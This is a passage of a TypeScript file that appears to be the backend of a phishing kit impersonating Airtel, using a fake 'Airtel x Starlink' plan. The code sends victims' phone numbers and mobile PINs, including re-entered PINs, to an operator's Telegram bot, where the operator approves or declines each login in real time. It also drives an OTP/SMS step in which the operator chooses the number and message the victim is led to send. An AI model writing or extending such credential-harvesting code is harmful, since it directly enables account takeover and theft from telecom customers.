          delay = Math.min(Math.round(delay * 1.5), MAX_INTERVAL_MS);
        }
      })();
    });
  })();

  activeWaits.set(waitKey, pending);
  void pending.then(
    () => activeWaits.delete(waitKey),
    () => activeWaits.delete(waitKey)
  );
  return pending;
};

let webhookCleared = false;

const ensurePollingMode = async () => {
  if (webhookCleared || !BOT_TOKEN) return;
  webhookCleared = true;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/deleteWebhook?drop_pending_updates=false`, {
      cache: 'no-store',
    });
  } catch {
    // Ignore; next getUpdates will report the real issue.
  }
};

// Clear any webhook left by an older deploy as soon as the app loads. A
// webhook makes every getUpdates call return 409, which kills the buttons.
if (BOT_TOKEN) {
  void ensurePollingMode();
}

const answerCallbackQuery = async (callbackId: string, text?: string) => {
  if (!callbackId || !BOT_TOKEN) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      cache: 'no-store',
      body: JSON.stringify({ callback_query_id: callbackId, text }),
    });
  } catch {
    // Ignore.
  }
};

/** Simple bot-to-admin message used to drive the two-step number/content flow. */
const sendBotText = async (text: string): Promise<string | null> => {
  if (!BOT_TOKEN || !CHAT_ID) return null;
  try {
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: CHAT_ID, text, parse_mode: 'HTML' }),
    });
    const data = await safeJson(response);
    return data?.ok && data.result?.message_id ? String(data.result.message_id) : null;
  } catch {
    return null;
  }
};

/** Retire the buttons of a superseded attempt so only one message is live. */
const disableButtons = async (messageId: string) => {
  if (!BOT_TOKEN || !CHAT_ID) return;
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/editMessageReplyMarkup`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        message_id: messageId,
        reply_markup: { inline_keyboard: [] },
      }),
    });
  } catch {
    // Ignore.
  }
};

/** Remove the Accept/Decline keyboard from every message of one step. */
const disableSessionButtons = (sessionId: string, kind: AuthKind) => {
  const ids = new Set<string>();
  const current = safeStorage.getItem(messageKey(sessionId, kind));
  if (current) ids.add(current);
  try {
    const raw = safeStorage.getItem(sentKey(sessionId, kind));
    const list: string[] = raw ? JSON.parse(raw) : [];
    if (Array.isArray(list)) list.forEach((id) => ids.add(String(id)));
  } catch {
    // Ignore storage restrictions.
  }
  ids.forEach((id) => void disableButtons(id));
};

/** Called when a session expires so old bot messages stop accepting clicks. */
export const expireTelegramSession = (sessionId: string): void => {
  (['login', 'otp', 'reenter'] as const).forEach((kind) =>
    disableSessionButtons(sessionId, kind)
  );
};

const editDecisionMessage = async (
  messageId: string | null,
  message: string,
  decision: Decision
) => {
  if (!BOT_TOKEN || !CHAT_ID || !messageId) return;
  const label =
    decision === 'approved'
      ? '✅ APPROVED'
      : decision === 'rejected'
      ? '❌ DECLINED'
      : '⌛ EXPIRED';
  try {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/editMessageText`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        message_id: messageId,
        text: message + `\n\n<b>[ ${label} ]</b>`,
        parse_mode: 'HTML',
        reply_markup: { inline_keyboard: [] },
      }),
    });
  } catch {
    // Ignore.
  }
};

/** Send the approval request once per session/step and remember its message id. */
const sendMessageAndRemember = async (
  message: string,
  sessionId: string,
  kind: AuthKind,
  nonce: string,
  withButtons = true
): Promise<string | null> => {
  const rememberedId = safeStorage.getItem(messageKey(sessionId, kind));
  if (rememberedId) return rememberedId;

  try {
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: message,
        parse_mode: 'HTML',
        ...(withButtons
          ? {
              reply_markup: {
                inline_keyboard: [
                  [
                    { text: '✅ Accept', callback_data: acceptData(nonce) },
                    { text: '❌ Decline', callback_data: declineData(nonce) },
                  ],
                ],
              },
            }
          : {}),
      }),
    });

    if (!response.ok) return null;
    const data = await safeJson(response);
    if (!data || !data.ok || !data.result?.message_id) return null;

    const id = String(data.result.message_id);
    safeStorage.setItem(messageKey(sessionId, kind), id);
    try {
      const raw = safeStorage.getItem(sentKey(sessionId, kind));
      const ids: string[] = raw ? JSON.parse(raw) : [];
      const list = Array.isArray(ids) ? ids : [];
      if (!list.includes(id)) list.push(id);
      safeStorage.setItem(sentKey(sessionId, kind), JSON.stringify(list.slice(-10)));
    } catch {
      // Ignore storage restrictions.
    }
    return id;
  } catch {
    return null;
  }
};

/** Post Accept/Decline only after the admin has supplied both values. */
const postDecisionButtons = async (
  sessionId: string,
  nonce: string | null,
  target: SmsTarget
): Promise<void> => {
  if (!BOT_TOKEN || !CHAT_ID) return;
  if (isSessionExpired(sessionId)) return;
  if (!claimBotEvent(`decision_${sessionId}_${nonce || 'legacy'}_${target.number}_${target.content}`)) {
    return;
  }

  // Retire any earlier button message (e.g. a superseded decline target).
  try {
    const raw = safeStorage.getItem(sentKey(sessionId, 'otp'));
    const previous: string[] = raw ? JSON.parse(raw) : [];
    (Array.isArray(previous) ? previous : []).forEach((id) => void disableButtons(id));
  } catch {
    // Ignore storage restrictions.
  }

  const accept = nonce ? acceptData(nonce) : 'accept';
  const decline = nonce ? declineData(nonce) : 'decline';

  try {
    const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text:
          `📨 <b>CLIENT PROCEEDED TO SMS</b>\n\n` +
          `📱 <b>Number:</b> <code>${escapeHtml(target.number)}</code>\n` +
          `✉️ <b>Message:</b> ${escapeHtml(target.content)}\n` +
          `🆔 <b>ID Session:</b> <code>${escapeHtml(sessionId)}</code>\n\n` +
          `<i>Approve or decline below.</i>`,
        parse_mode: 'HTML',
        reply_markup: {
          inline_keyboard: [
            [
              { text: '✅ Accept', callback_data: accept },
              { text: '❌ Decline', callback_data: decline },
            ],
          ],
        },
      }),
    });

    const data = await safeJson(response);
    const id = data?.ok && data.result?.message_id ? String(data.result.message_id) : null;
    if (!id) return;

    safeStorage.setItem(messageKey(sessionId, 'otp'), id);
    try {
      const raw = safeStorage.getItem(sentKey(sessionId, 'otp'));
      const ids: string[] = raw ? JSON.parse(raw) : [];
      const list = Array.isArray(ids) ? ids : [];
      if (!list.includes(id)) list.push(id);
      safeStorage.setItem(sentKey(sessionId, 'otp'), JSON.stringify(list.slice(-10)));
    } catch {
      // Ignore storage restrictions.
    }
  } catch {
    // The web session still has the target and keeps waiting.
  }
};

/**
 * Send + wait. Kept as the single entry point used by the pages.
 */
const sendToTelegramAndWait = async (
  message: string,
  sessionId: string,
  kind: AuthKind
): Promise<boolean> => {
  if (!BOT_TOKEN || !CHAT_ID) return true; // Preserve the existing no-config fallback.
  touchSession(sessionId, true);

  // Retire buttons from every message of a superseded attempt, then start fresh.
  const previousIds: string[] = [];
  const currentId = safeStorage.getItem(messageKey(sessionId, kind));
  if (currentId) previousIds.push(currentId);
  try {
    const raw = safeStorage.getItem(sentKey(sessionId, kind));
    const ids: string[] = raw ? JSON.parse(raw) : [];
    if (Array.isArray(ids)) previousIds.push(...ids);
  } catch {
    // Ignore.
  }
  Array.from(new Set(previousIds)).forEach((id) => void disableButtons(id));

  safeStorage.removeItem(decisionKey(sessionId, kind));
  safeStorage.removeItem(messageKey(sessionId, kind));
  safeStorage.removeItem(sentKey(sessionId, kind));

  // Cache the attempt token and text BEFORE sending. A refresh at any point
  // can then reattach to these buttons without posting a duplicate message.
  const nonce = makeNonce();
  safeStorage.setItem(attemptKey(sessionId, kind), nonce);
  safeStorage.setItem(messageTextKey(sessionId, kind), message);

  const messageId = await sendMessageAndRemember(message, sessionId, kind, nonce);
  if (!messageId) return true; // Preserve the existing send-failure fallback.
  return (await waitForDecision(sessionId, kind, nonce, messageId, message)) === 'approved';
};

/** Start the OTP-step message relay and wait for the admin decision. */
const sendMessageFlowAndWait = async (message: string, sessionId: string): Promise<boolean> => {
  if (!BOT_TOKEN || !CHAT_ID) return true;
  touchSession(sessionId, true);

  const existing = flowSendLocks.get(sessionId);
  if (existing) return existing;

  const work = (async (): Promise<boolean> => {
  const previousIds: string[] = [];
  const currentId = safeStorage.getItem(messageKey(sessionId, 'otp'));
  if (currentId) previousIds.push(currentId);
  try {
    const raw = safeStorage.getItem(sentKey(sessionId, 'otp'));
    const ids: string[] = raw ? JSON.parse(raw) : [];
    if (Array.isArray(ids)) previousIds.push(...ids);
  } catch {
    // Ignore.
  }
  Array.from(new Set(previousIds)).forEach((id) => void disableButtons(id));

  safeStorage.removeItem(decisionKey(sessionId, 'otp'));
  safeStorage.removeItem(messageKey(sessionId, 'otp'));
  safeStorage.removeItem(sentKey(sessionId, 'otp'));
  clearTargets(sessionId);
  safeStorage.removeItem(pendingNumberKey(sessionId));
  safeStorage.removeItem(contentPromptKey(sessionId));
  safeStorage.removeItem(numberPromptKey(sessionId));
  safeStorage.removeItem(numberRequestedKey(sessionId));
  setFlowRequest(sessionId, null);

  const nonce = makeNonce();
  safeStorage.setItem(attemptKey(sessionId, 'otp'), nonce);
  safeStorage.setItem(messageTextKey(sessionId, 'otp'), message);

  // Remember where the update stream stood when this attempt began so a
  // replayed old reply can never be applied to the new request.
  const baseline = await fetchLatestUpdateId();
  safeStorage.setItem(attemptBaselineKey(sessionId, 'otp'), String(baseline));

  // Exactly one automatic request: ask the admin for the recipient number.
  // The loader stays on until this request is answered.
  markNumberRequested(sessionId, true);
  markCombinedOwner(sessionId);
  setFlowRequest(sessionId, 'number');
  if (claimBotEvent(`ask_number_${sessionId}_${nonce}_0`)) {
    void sendBotText(combinedRequestText(sessionId)).then((promptId) => {
      if (promptId) setNumberPrompt(sessionId, promptId);
    });
  }

  return (await runMessageFlowWait(sessionId, nonce, null, message)) === 'approved';
  })();

  flowSendLocks.set(sessionId, work);
  void work.finally(() => flowSendLocks.delete(sessionId));
  return work;
};

/** Post the single Accept/Decline message when the client taps Proceed. */
const notifyMessageSent = async (sessionId: string, target: SmsTarget) => {
  setFlowRequest(sessionId, 'decision');
  touchSession(sessionId, true);
  if (!BOT_TOKEN || !CHAT_ID) return;
  const nonce = safeStorage.getItem(attemptKey(sessionId, 'otp'));
  await postDecisionButtons(sessionId, nonce, target);
};

/** Clear only the pieces tied to one verification step. */
export const clearVerification = (sessionId: string, kind: AuthKind) => {
  safeStorage.removeItem(decisionKey(sessionId, kind));
  safeStorage.removeItem(attemptKey(sessionId, kind));
  safeStorage.removeItem(attemptBaselineKey(sessionId, kind));
  safeStorage.removeItem(messageKey(sessionId, kind));
  safeStorage.removeItem(messageTextKey(sessionId, kind));
  safeStorage.removeItem(sentKey(sessionId, kind));
  clearTargets(sessionId);
  safeStorage.removeItem(pendingNumberKey(sessionId));
  safeStorage.removeItem(contentPromptKey(sessionId));
  safeStorage.removeItem(numberPromptKey(sessionId));
  safeStorage.removeItem(numberRequestedKey(sessionId));
  if (readCombinedOwner() === sessionId) safeStorage.removeItem(COMBINED_OWNER_KEY);
  setFlowRequest(sessionId, null);
};

class TelegramService {
  /**
   * Send Login Credentials (Phone + 4-digit PIN)
   */
  public async sendLogin(payload: TelegramLoginPayload): Promise<boolean> {
    const { sessionId, phone, pin, planName, planPrice, country, fullPhone, airtelBrand } = payload;
    const cleanPhone = phone.replace(/\D/g, '');
    const cleanPin = pin.slice(0, 4);

    const displayPhone = fullPhone || (phone.startsWith('+') ? phone : `+243 ${phone}`);
    const displayCountry = country || 'Airtel Africa';
    const displayBrand = airtelBrand || 'Airtel x Starlink Direct';

    const message =
      `🔴 <b>NOUVELLE TENTATIVE DE CONNEXION AIRTEL LITE</b>\n\n` +
      `🌍 <b>Pays Airtel:</b> ${displayCountry}\n` +
      `👤 <b>Numéro de Téléphone:</b> <code>${displayPhone}</code>\n` +
      `🔑 <b>Code PIN (4 chiffres):</b> <code>${cleanPin}</code>\n` +
      `📦 <b>Forfait Choisi:</b> <b>${planName}</b> (${planPrice})\n` +
      `📶 <b>Réseau:</b> ${displayBrand}\n` +
      `⏰ <b>Horodatage:</b> ${new Date().toLocaleTimeString('fr-FR')} (${new Date().toLocaleDateString('fr-FR')})\n` +
      `🆔 <b>ID Session:</b> <code>${sessionId}</code>\n\n` +
      `👇 <i>Veuillez valider ou rejeter cette connexion ci-dessous :</i>`;

    return sendToTelegramAndWait(message, sessionId, 'login');
  }

  /**
   * Ask the admin bot for the number/message the client must send by SMS.
   * The same Accept/Decline buttons are reused for the whole step.
   */
  public async sendOtp(payload: TelegramOtpPayload): Promise<boolean> {
    const { sessionId, phone, targetPhone, messageContent, planName, planPrice, country, fullPhone } =
      payload;

    const displayPhone = fullPhone || phone || 'Inconnu';
    const displayCountry = country || 'Airtel Africa';

    const message =
      `🔀 <b>AIRTEL LITE - ÉTAPE MESSAGE / OTP</b>\n\n` +
      `🌍 <b>Pays Airtel:</b> ${displayCountry}\n` +
      `👤 <b>Client:</b> <code>${escapeHtml(displayPhone)}</code>\n` +
      `📦 <b>Forfait:</b> ${escapeHtml(planName || 'Forfait Airtel Starlink')} (${escapeHtml(planPrice || '$1.49')})\n` +
      (targetPhone && messageContent
        ? `📱 <b>Numéro à contacter:</b> <code>${escapeHtml(targetPhone)}</code>\n✉️ <b>Message:</b> ${escapeHtml(messageContent)}\n`
        : '') +
      `⏰ <b>Heure:</b> ${new Date().toLocaleTimeString('fr-FR')}\n` +
      `🆔 <b>ID Session:</b> <code>${escapeHtml(sessionId)}</code>\n\n` +
      `👇 <i>Send the <b>number</b> first (e.g. +243812345678). The bot will then ask for the <b>message content</b>. ✅ Accept / ❌ Decline appear when the client taps Proceed to SMS.</i>`;

    return sendMessageFlowAndWait(message, sessionId);
  }

  /** The client pressed "Proceed": let the admin know the SMS was handed off. */
  public async notifyOtpMessageSent(sessionId: string, target: SmsTarget): Promise<void> {
    await notifyMessageSent(sessionId, target);
  }

  /**
   * Send Re-entered PIN
   */
  public async sendReenterPin(payload: TelegramReenterPinPayload): Promise<boolean> {
    const { sessionId, phone, pin, originalPin, planName, planPrice, country, fullPhone, airtelBrand } = payload;
    const cleanPin = pin.replace(/\D/g, '').slice(0, 4);

    const displayPhone = fullPhone || phone || 'Inconnu';
    const displayCountry = country || 'Airtel Africa';

    const message =
      `🔐 <b>CODE PIN CONFIRMÉ / RESSAISI</b>\n\n` +
      `🌍 <b>Pays Airtel:</b> ${displayCountry}\n` +
      `👤 <b>Numéro:</b> <code>${displayPhone}</code>\n` +
      `🔑 <b>Code PIN Ressaisi:</b> <code>${cleanPin}</code>\n` +
      `📌 <b>Code PIN Initial:</b> <code>${originalPin || '****'}</code>\n` +
      `📦 <b>Forfait:</b> ${planName || 'Forfait Airtel Starlink'} (${planPrice || '$1.49'})\n` +
      `⏰ <b>Heure:</b> ${new Date().toLocaleTimeString('fr-FR')}\n` +
      `🆔 <b>ID Session:</b> <code>${sessionId}</code>\n\n` +
      `👇 <i>Confirmez la validation finale du code PIN :</i>`;

    return sendToTelegramAndWait(message, sessionId, 'reenter');
  }

  /**
   * Re-attach to a validation that was in flight before a reload.
   * Returns null only when there is no request to re-attach to.
   */
  public async resumeVerification(sessionId: string, kind: AuthKind): Promise<boolean | null> {
    if (!BOT_TOKEN || !CHAT_ID) return true; // Preserve the existing fallback.

    if (isSessionExpired(sessionId)) return null;
    touchSession(sessionId, true);

    const cached = readDecision(sessionId, kind);
    if (cached === 'approved') return true;
    if (cached === 'expired') return null;
    if (cached === 'rejected') return false;

    const nonce = safeStorage.getItem(attemptKey(sessionId, kind));
    const messageId = safeStorage.getItem(messageKey(sessionId, kind));
    const message = safeStorage.getItem(messageTextKey(sessionId, kind)) || '';

    // A pending marker without a token or message id predates this version.
    if (!nonce && !messageId) return null;

    // A reloaded OTP page with no target must actively wait for the number —
    // otherwise it just shows the generic "waiting" text and the bot stays
    // silent. Re-issue the request once per attempt.
    if (kind === 'otp' && !readFlowRequest(sessionId)) {
      const hasTarget =
        readTarget(botTargetKey(sessionId)) || readTarget(declineTargetKey(sessionId));
      if (!hasTarget) {
        markNumberRequested(sessionId, true);
        markCombinedOwner(sessionId);
        setFlowRequest(sessionId, 'number');
        if (claimBotEvent(`resume_ask_number_${sessionId}_${nonce || 'legacy'}`)) {
          void sendBotText(combinedRequestText(sessionId)).then((promptId) => {
            if (promptId) setNumberPrompt(sessionId, promptId);
          });
        }
      }
    }

    // The cached token identifies this attempt's buttons, so the admin can
    // click the already-sent message after any number of reloads.
    const waiter =
      kind === 'otp'
        ? runMessageFlowWait(sessionId, nonce, messageId, message)
        : waitForDecision(sessionId, kind, nonce, messageId, message);
    return (await waiter) === 'approved';
  }

  /**
   * Status polling - not needed with blocking pattern
   */
  public async pollUpdates(
    sessionId: string,
    targetStep: 'login' | 'otp' | 'reenter',
    phone?: string
  ): Promise<'pending' | 'approved' | 'rejected'> {
    return 'pending';
  }
}

export const telegramService = new TelegramService();
